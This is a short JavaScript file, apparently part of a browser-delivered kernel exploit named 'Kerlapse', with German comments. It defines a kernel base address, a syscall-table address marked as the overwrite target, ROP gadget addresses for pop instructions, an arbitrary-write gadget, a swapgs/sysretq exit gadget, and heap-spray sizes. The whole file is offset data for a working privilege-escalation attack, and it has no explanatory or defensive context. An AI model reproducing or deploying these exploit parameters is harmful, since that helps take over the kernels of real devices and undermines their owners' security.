window.KerlapseOffsets = {
    // Die verifizierten Adressen aus dem Dump
    KERNEL_BASE: 0xffffffff80210000n,
    SYSENT_TABLE: 0xffffffff81093760n, // Ziel: ungenutzter Syscall-Handler
    
    // Gadgets
    POP_RAX: 0xffffffff80498da9n,
    POP_RBX: 0xffffffff80465641n,
    POP_RCX: 0xffffffff804993ban,
    POP_R11: 0xffffffff81e97eb1n,
    POP_RSP: 0xffffffff8049974an,
    
    // Arbitrary Write (mov [rbx], rax)
    ARBITRARY_WRITE: 0xffffffff8048703fn,
    
    // Clean Exit (swapgs; sysretq)
    SWAPGS_SYSRETQ: 0xffffffff8045fd14n,
    
    SPRAY_COUNT: 500,
    ARRAY_ELEMENTS: 96 // 768 Bytes
};
